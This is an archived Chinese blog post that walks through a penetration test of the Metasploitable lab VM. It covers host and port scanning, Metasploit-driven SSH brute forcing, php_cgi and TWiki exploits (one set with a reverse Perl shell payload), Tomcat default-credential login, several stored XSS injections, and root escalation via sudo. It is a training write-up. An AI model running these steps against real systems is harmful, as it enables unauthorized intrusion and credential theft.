---
title: Metasploitable渗透测试
author: Tubby Little Hero
blog_name: Tubby Little Hero
blog_url: https://tubby-little-hero.github.io/
source_url: https://tubby-little-hero.github.io/2026/01/11/Metasploitable
published_at: '2026-01-11'
archived_at: '2027-01-01'
category: 01-web-security
tags:
- web渗透
- 实战
summary: 靶场渗透
license: 版权归原作者所有
content_hash: sha256:01668b1c8ec4bd3823b32eb3d97708dc46a72542bba2c9b3e8526223f9f092c6
---

> **原文标题**：Metasploitable渗透测试
> **作者 / 博客**：Tubby Little Hero（[Tubby Little Hero](https://tubby-little-hero.github.io/)）
> **原文链接**：<https://tubby-little-hero.github.io/2026/01/11/Metasploitable>
> **发布日期**：2026-01-11 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

Metasploitable靶机渗透测试报告

1. # 信息收集
2. ## 主机探测

- 使用`arp-scan -l`发现目标靶机的IP地址是192.168.5.135

```bash
arp-scan -l
```

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=ZjhhZTI4NmY1ZjFiNDVhZjRlYTU5ZGNhNzdlNTA2YWFfallYZEdrakxEMXV0bzVMbnM5T3pQZE1kOXhaQWhGRFFfVG9rZW46U0pxWWIxeXlTb21tVmh4MlB4cGNua1lvbmhlXzE3NzM5MTcyNjk6MTc3MzkyMDg2OV9WNA)

1. ## 端口扫描

- 使用`nmap -sS -sV -sC -p- 192.168.5.135`发现目标靶机开启了：21，22，23，25，53，80，139，445，3306，5432，8009，8180端口。

```bash
nmap -sS -sV -sC -p- 192.168.5.135
```

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=NDI1Y2U3NzY5MDhjYzRlMTBiMzRhNWIwNWJjYzBmYTBfeGJoaGV3b29SSEtQenpJWm9tcG9qS2lqZjlnRGIyMDVfVG9rZW46QVlBeWJCNmJnb3BRZ3N4QTdnVmNaVUR5bkxkXzE3NzM5MTcyNjk6MTc3MzkyMDg2OV9WNA)

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=ODgwNWYzZTBhOWZlMjE4ZWEyZmFhODZmYTNkYThhNDRfUVhwOGJ5Y0k0VGdGQ01ZeWcxT2JYVXRFS212SVhIRUVfVG9rZW46TGc3cWJ2YWc2b0UzSEJ4UEpHMmN0TXFlbmxoXzE3NzM5MTcyNjk6MTc3MzkyMDg2OV9WNA)

1. ## 目录扫描

- 使用 ``` dirb ``http://192.168.5.135/ ``` 扫描目标IP目录。

```bash
dirb http://192.168.5.135/
```

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=NDdkYmNiNmM1NTg1YmRjNjgzMzg0YmQwZTMyNmMwMGJfS0toSFlMNVIzWk9ra01pTmpMRkRMckFsaXFTVXVkNGFfVG9rZW46WENOSWJ6MFdxbzNZbVJ4bTR4OWM5akJnbmZoXzE3NzM5MTcyNjk6MTc3MzkyMDg2OV9WNA)

- 使用``` dirb ``http://192.168.11.13``5：8180 ```扫描目标IP目录。

```bash
dirb http://192.168.11.135：8180
```

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=YjU4NThhMTE3NDQ5MTI0N2EzMGQ0OWUwN2M4NDBkODJfSmoyNURrcVRLWVhtWUlGUW1ldm1nNjRXMXpMTWY2N0tfVG9rZW46VVJ2N2JoYWhmb1lqaTB4Y1NpcGNFOGpKbmlnXzE3NzM5MTcyNjk6MTc3MzkyMDg2OV9WNA)

1. # 渗透阶段
2. ## 21端口的FTP服务

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=OWU2MDNkMzU0NzM2YmIzYmUyYjhhYjQxMWIwZDFhYjFfZ1ppRW5Ga3FIMTN5dWtGcXNQNnhOMEpqcm44eEtyZ3JfVG9rZW46VTl4emJuYnhtb0sxa0R4SlN5MGNmaUN0bnJpXzE3NzM5MTcyNjk6MTc3MzkyMDg2OV9WNA)

用版本号看看有没有漏洞

除了1.3.1其他都有我服了

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=YzgyYTE0MWVlOTE4NjJlNzViOWIxNmEwY2YyNDAwMDNfZ01FWW9rR2xON3dkVHNwUVlKWENndXRWOWZmRlBNUWNfVG9rZW46U1VTYmJNYWdzb2JLTEV4QnpQSGNtQW9xblljXzE3NzM5MTcyNjk6MTc3MzkyMDg2OV9WNA)

1. ## 22端口的SSH服务

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=NGY5MjFmMmNmYTg2OTg3YzkyZTVmMWU4YTZmODI1NWJfbnJQR3pJMldRR0tCNjg1b3RNZ0FnSWZVdXljbTJ4YlNfVG9rZW46U0xhVmI4UVJJb29BUHh4OXh2TWNIZWRKbnhkXzE3NzM5MTcyNjk6MTc3MzkyMDg2OV9WNA)

网上搜索扫描发现是有漏洞的

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=YzAzYWVhZGFmYzUyYjY1NWY4Y2EzYzVjODgxNTY2NzlfT25mdEdoVVJFbG85TDlYOEw3UUVpb0ZucTlxeENxSU1fVG9rZW46SDhMeWJSWm1Lb0gycEV4N2lEZWNvb3IwbkpkXzE3NzM5MTcyNjk6MTc3MzkyMDg2OV9WNA)

用`msfconsle`进一步探测

```bash
search ssh_login
```

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=ZTQ0NjRjMGJiYjgyMGE3M2VlMDJjYzJkNTA0Njk4ZWJfQkVqbnFFbWNzb0Z1aTlSdnFhTG0wUEVQMW1YNDZZRHBfVG9rZW46VHVBT2J4TlRkb3JRRWR4SnZmVWMxc3JFbnpmXzE3NzM5MTcyNjk6MTc3MzkyMDg2OV9WNA)

- 这里我们选择模块0进行暴力破解。

```bash
use 0
```

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=YTI4NDA5YzA0MmI1Nzc2YzE0NDgyNjU4ZDQ5ZjQ5MWVfMmFRMmR0V2JzRjdzQ1k3dVRaWXZ0ZzZzbjBjcnZkb25fVG9rZW46VXdRYWJCanFJb0tFZ094U09nMmMzT1ZVbjZrXzE3NzM5MTcyNjk6MTc3MzkyMDg2OV9WNA)

- 之后配置好域名，账号密码字典以及线程数即可。

```bash
set RHOST 192.168.5.135
set USERPASS_FILE /usr/share/wordlists/rockyou.txt
set USER_FILE /usr/share/wordlists/metasploit/unix_users.txt
```

- 开始运行，可以看到成功地拿到了连接的账号密码。

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=OWU1M2U4NmFiOTdiZTE1NmJhM2NmYTE3N2RkMWNkMzdfcE4xaHVDSGU3c3VqNlF5RHR5cDRBVGR2V215c2ZxdFFfVG9rZW46WHdxYmJDRUUzbzR6bHl4dVdoY2NCNGNYblVjXzE3NzM5MTcyNjk6MTc3MzkyMDg2OV9WNA)

1. ## 23端口的Telnet服务

用 `msfconsole` 扫描漏洞

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=MzQ1NzNmYjNiYzMxNGJlMTZiNGQzY2YxOGMyYjliZWFfM3ZBWHVsMDlDSjBZQnp1YUxONG11em1sOVY5RDczSURfVG9rZW46RTdLZGJvSmtOb1Nrdm54VG5DQWM3Yk05bm1mXzE3NzM5MTcyNjk6MTc3MzkyMDg2OV9WNA)

用这个漏洞模块

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=ZGZlYjA1NDZiZDg5ZDYxOWVjYzA1ZWZmYzMzMTQxNmVfdFF6dDdXNU9jTm9WOHBQSjRnQVFKY2ZzRFJSZUd6ZWJfVG9rZW46WWpJbGJEckx0b3oxaFF4MUFOMGNaR3RBbkRlXzE3NzM5MTcyNjk6MTc3MzkyMDg2OV9WNA)

其实是可以知道默认账密的，网上能扫到，但是还是选择暴力破解

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=ZTVhYjA2ZWNhZWMyMjk4YjQ5OGJjMDJmZWEyZTNlMjhfQ3NpazZEOGdDWUFSNHFVbjBHazhCdjF4WFpyenNTbTNfVG9rZW46UVJLVmJsUERTb0RCQ1p4WWZkVmM4aDlQbkNkXzE3NzM5MTcyNjk6MTc3MzkyMDg2OV9WNA)

使用 `telnet` 连接

```bash
telnet 192.168.5.135
```

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=ZDZhYzJhYTI0NmY1OTI5MzQyNjIzZWExMGIwOGQyYTFfbUlST1lwbEZ3eUU0TjI2dEViMG1mTGhlcTc2czNJemFfVG9rZW46UlppSGJaZ3B6b2JkaTl4djlDTGN0OE9OblJiXzE3NzM5MTcyNjk6MTc3MzkyMDg2OV9WNA)

1. ## 80端口的 phpinfo 文件

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=ODg1YmM2YWE0YzBkZDE3MmQ4OGE0ZmE2Yzg4NzM4YjJfaVJIaExweTJYcU5lNndtQmkxZ1Vndnlqa2F6OE91VXhfVG9rZW46T3U4WmJ0azMybzA5Q2V4Rm5RWWNOazZObmxnXzE3NzM5MTcyNjk6MTc3MzkyMDg2OV9WNA)

在网上可以搜到这个版本的 php 有远程代码连接漏洞

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=MmQ0MTY0N2NiYTMyNWNmZTQ2YjU3YjFjODUyOTcwOGZfbTB0ekkyM0tiZXZmWENzeE1HdGtqMm9jTHV3cWJFR0JfVG9rZW46R1E5MmJtaWNXb0pHZkN4amo1TGN2V2E3blBiXzE3NzM5MTcyNjk6MTc3MzkyMDg2OV9WNA)

在 msfconsole 里面搜索

```bash
search php_cgi
```

使用第一个也就是 `use 0`

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=NTFmMDA3YTNkNzJlM2U4NTNlZGNjOTU5NGRmNmEyNGVfQ3h6TEp4MXNCUXZuV1BqMldkNHV3cTQwbHRlM2JNOHJfVG9rZW46RTZRVGJleXVnb0xzMmJ4em41WmNXeWtPblFmXzE3NzM5MTcyNjk6MTc3MzkyMDg2OV9WNA)

使用攻击模块，做好配置

```bash
set rhost 192.168.5.135
run
```

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=Y2IxYzM2OWJhNDE2ZDU5M2U4NzcyMzQ4ZDBlYTljNjFfQ0c2aUhGTmRnUmJSS1V5SmhIbHpVcktISVExR0hQS21fVG9rZW46UzZvM2JPWmZUb2dwUWd4eWx2aGN5ZXdjblNoXzE3NzM5MTcyNjk6MTc3MzkyMDg2OV9WNA)

## 2.5 80端口的 Twiki

在 msfconsole 中搜索它的 nday

用 `search Twiki`

发现第二个可能是我们可以用到的

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=YTAyYTZiMjE5ZTA4NGRjOTc4ZDFiNzRjZWRiODIzODVfYXBvdVZTSEwwVmIyOENsMWVhNmRmS1h2cEtJYUIxUk1fVG9rZW46VXdJRGJBcFlvb1pXaTZ4Sk1zd2Nqck1tbkxoXzE3NzM5MTcyNjk6MTc3MzkyMDg2OV9WNA)

```bash
use 1
show options
```

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=MGM2YzNhZjYwZDNkMjc5ZWQzMWJlZjYyZTc1M2EzZDRfU28zeVd6Mlc5bzJYeHdIcUlBUzBqT2plWmZ3YVI5UUFfVG9rZW46WVJ2S2JWQWhGb0s5aTR4TkZuc2NEOFFVbkNjXzE3NzM5MTcyNjk6MTc3MzkyMDg2OV9WNA)

然后配置我们的攻击模块

```bash
set rhost 192.168.5.135
set payload /cmd/unix/reverse_perl
run
```

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=NDI4ZTVmYjM1OGJhMGZlZTJiOTAxYzA5ZGE4MzQ3NjNfTmdBYmFyNmIxU202akxKSGhFeUlsQTR3dlp5ZnlCcWNfVG9rZW46VVcwQWJXMEMxbzZZWXd4Y09JcGM4aFJjbmpoXzE3NzM5MTcyNjk6MTc3MzkyMDg2OV9WNA)

1. ## 8180端口的Apache服务

8180的Apache服务我们可以通过暴力破解获得账号密码

账密都为 `tomcat`

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=ZTgwMThhMzc0NDcyNjc0Yjk2MjRjZTAwOTlhNWU0ZGVfSTdlZ05XYXpWN0pSM2dTWHN2ZHl1Y2M1aTVaWlA5ZU1fVG9rZW46UVFFdWJDUHhSb1RBbWl4Q1VqdWNCcUZZbjZmXzE3NzM5MTcyNjk6MTc3MzkyMDg2OV9WNA)

就可以登录到管理员页面

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=MDk0NmJhMDc2OGY5YzBkMDM1NGVhNDExZjU5Y2E2NWNfaWo2ZnBocjIzSXpKbUg4NVJPaWlLMGhjall6SFY1cUVfVG9rZW46QXpkT2IwRnNsbzdtMUV4VlpiWWM2cW5kbjljXzE3NzM5MTcyNjk6MTc3MzkyMDg2OV9WNA)

1. ### Mail Sessions的存储型XSS（1个）

- 新建一个Mail Session，在内容里面植入XSS恶意代码。

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=YWVjYTM4YTRmNTZlODM2NTY1NWJjYmFiZGVhNTg0NjdfOVJJcVRtVEZOSjhYT2Z2enVNMTRBdDI1QVdMVzFVWnhfVG9rZW46RDFDSWJKbVNKb2tROGR4aFc5a2NNY3BnbkdjXzE3NzM5MTcyNjk6MTc3MzkyMDg2OV9WNA)

- 成功弹窗。

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=NDA1YTRhNDBhOGYxMDhiYWFjMTU4YWMxM2U2ZjQ2ODVfa3hEVWwzTU5YTnBEblNZQk1NMnI5STVRRGpVMENhYUxfVG9rZW46UG53cGJxOUhKb0Fqc0Z4elE4RGNGR0ZNbjliXzE3NzM5MTcyNjk6MTc3MzkyMDg2OV9WNA)

1. ### Environment Entries的存储型XSS（2个）

- 新建一个Environment Entries，在内容里面植入XSS恶意代码。

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=NWZkM2VhYzBiYmM5NThkMjU2Y2M1M2VmNWEyNzcyZjFfQU90bHJXN3g3eWlCSUVTNXpYMGNLa1hSWWl5Q3JMYlNfVG9rZW46VzJ3TmI2Q1E3b3lzN254MUZmZmNJREJtbmNPXzE3NzM5MTcyNjk6MTc3MzkyMDg2OV9WNA)

- 成功弹窗。

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=MWUzMDEzMDg5YzM4ZTMwOTU4YjE1NmJjMjZjMGJkNjRfc28zRGF2ZjVZTW9uY3Q2S3N4d21GQlJBcU5MaHdHMnpfVG9rZW46TmQ4VWJmN0Vib3pVQjh4SFhsMWNUSmIxbmtiXzE3NzM5MTcyNjk6MTc3MzkyMDg2OV9WNA)

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=ZWE4OTU1M2Q2ZGU3M2MxMjIwYWQxMDM3MjhkYjBmMzVfQmhOMXlub0NCNUMySFJmc20zSUtMUVpwRFV1aDVOdWJfVG9rZW46Q2ZaZWJHN0JBb1VTNmx4Z0VYTmNrdU1Cbk1kXzE3NzM5MTcyNjk6MTc3MzkyMDg2OV9WNA)

1. ### User Databases的存储型XSS（1个）

- 编辑已有的User Databases，在内容里面植入XSS恶意代码。

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=OWM0ZjM1N2ZiYjFlZGNmNjdlMWE0NWI3MjEwMDkzM2JfVm1HN3pSckJxeGxXR1FDd1pnY0VxejdNUTR5WFd5bk1fVG9rZW46UkZsMGJxWEFUbzRPMjZ4VmFxUWNNWkdpbk5QXzE3NzM5MTcyNjk6MTc3MzkyMDg2OV9WNA)

- 成功弹窗。

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=MjgxZDljOTZlMzlmMDg3NzJmNDc5Y2EyNDYwZDdiOThfN1U1dXR1bmI2ODZkdDB2MWZmQnYzZmZlMEkxdHp4VFRfVG9rZW46VElUM2JlUzhOb2dvM3F4NVI4aGNoWTFvbkFoXzE3NzM5MTcyNjk6MTc3MzkyMDg2OV9WNA)

1. ### Users的存储型XSS

- 可以编辑已有的用户或者新建用户，编辑它们的Full Name选项，在其中植入XSS恶意代码。

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=NDEzOTAzZGU2MzZiYmQyZDM1OWFkMjcyNjFmNTMxNDRfZnJadERSeVZ4WjhvaDVMdm1VUjFlSWNFODVEdlBtbWNfVG9rZW46R3h3N2JZMEFobzhsNTB4ZERPNWM3bVVwbjl3XzE3NzM5MTcyNjk6MTc3MzkyMDg2OV9WNA)

- 成功弹窗。

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=MDJmMDAzMGUzMzhmYzIyYzk0OWFlY2VmNTNkMTkwYzBfcWNpV3p0UmJWOFBkSGoyNTBnQXN5aGxzUExnb1F5WHBfVG9rZW46VHljaGJ4MEsyb3FjUVJ4VHJENGNINjhDblhmXzE3NzM5MTcyNjk6MTc3MzkyMDg2OV9WNA)

1. ### Groups的存储型XS

- 创建新的Groups，组名（Group Name）和描述（Description）栏都可以插入XSS恶意代码。

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=Mjc2MDNhMTQ0MzU2ZDgwZjA4MjdjYTNhZjg0ZGE1NzhfWFJ1OHZFMkhmbGpnTElLN0ZjN2JvR3JQb3BteHp6aFlfVG9rZW46V243d2Jnb2cyb2xMcEd4ZkRFYmNoVkFlblRnXzE3NzM5MTcyNjk6MTc3MzkyMDg2OV9WNA)

- 成功弹窗。

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=N2IzZjJhYjExMjM0ZmQ2MjRmYTYxMGI1NzEwY2EyNzdfRUxKYTZnd0lpNlR0aERGY3Y0bEtMWGYzR29mN081cnhfVG9rZW46WXo3TGJtUEo5b0lJMnJ4NnBudWNKN0V2bmFjXzE3NzM5MTcyNjk6MTc3MzkyMDg2OV9WNA)

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=Y2ZjNjJkOGFiZjdhOWRkNWFkNzc2N2Y3NjkyODhmNjRfclhIaU95c1pUVjlCVWpORHlucXUxckpKd251RVBkYWhfVG9rZW46SEdPSWJ5ZUZjb29tQUV4YUZWN2NSaUUzblRiXzE3NzM5MTcyNjk6MTc3MzkyMDg2OV9WNA)

1. ### Roles的存储型XSS

- 创建新的规则，其中规则名（Role Name）和描述（Description）栏都可以植入XSS恶意代码，或者编辑已有用户的描述（Description）向其中植入XSS恶意代码。

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=YWY0N2RhZmQ3NzFkMDFjY2Y5YzMxMzQ2Nzk3YWIzOTNfblliWlhINWpLMDU0SlR3WnJia2gxR0h4T0NBM0lZR0pfVG9rZW46U2cxNmJvTHREbzlHQ3R4UGdHWWN1dVdobnFjXzE3NzM5MTcyNjk6MTc3MzkyMDg2OV9WNA)

- 成功弹窗。

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=NjQ3M2I1MTdmMzZkY2FjMTNhZTE3ZWUwYWY0NDkyZGRfUUltYlNPeWpvRUMzQTNURWVDM0pDa0hBN1AydG9meFlfVG9rZW46RE1sSmJsakNWbzJQOWd4N3ZKNmM5Rllsbm9PXzE3NzM5MTcyNjk6MTc3MzkyMDg2OV9WNA)

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=MjNhYzZiNDUyYTU2OWE1ODVjYjY1NWEzMjBhNDMxM2ZfcTRjelFhN1N1WGYyWjNKd2JIQkpuVHlNbkhaSTNSQ3FfVG9rZW46SEpLbWIxUVhGb2hGTTB4R21ycWNQNzRibk5oXzE3NzM5MTcyNjk6MTc3MzkyMDg2OV9WNA)

1. # 提权阶段

用刚刚 `telnet` 登录的地方提权

我们刚刚已经拿到了用户密码，所以这里直接切换成root用户就可以实现提权。

```bash
sudo su
id
```

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=MjQ3ZWNhNDc5M2U4NTUyZjAyMzFmMThkODk5OWFlOGJfYlRoeG1LRkgyU2ZIdmRHYlRsakE1aVdDdENTTXZsV0FfVG9rZW46WmM2emJiZ2dob2FJcTZ4YXhPb2NRSndEblhiXzE3NzM5MTcyNjk6MTc3MzkyMDg2OV9WNA)
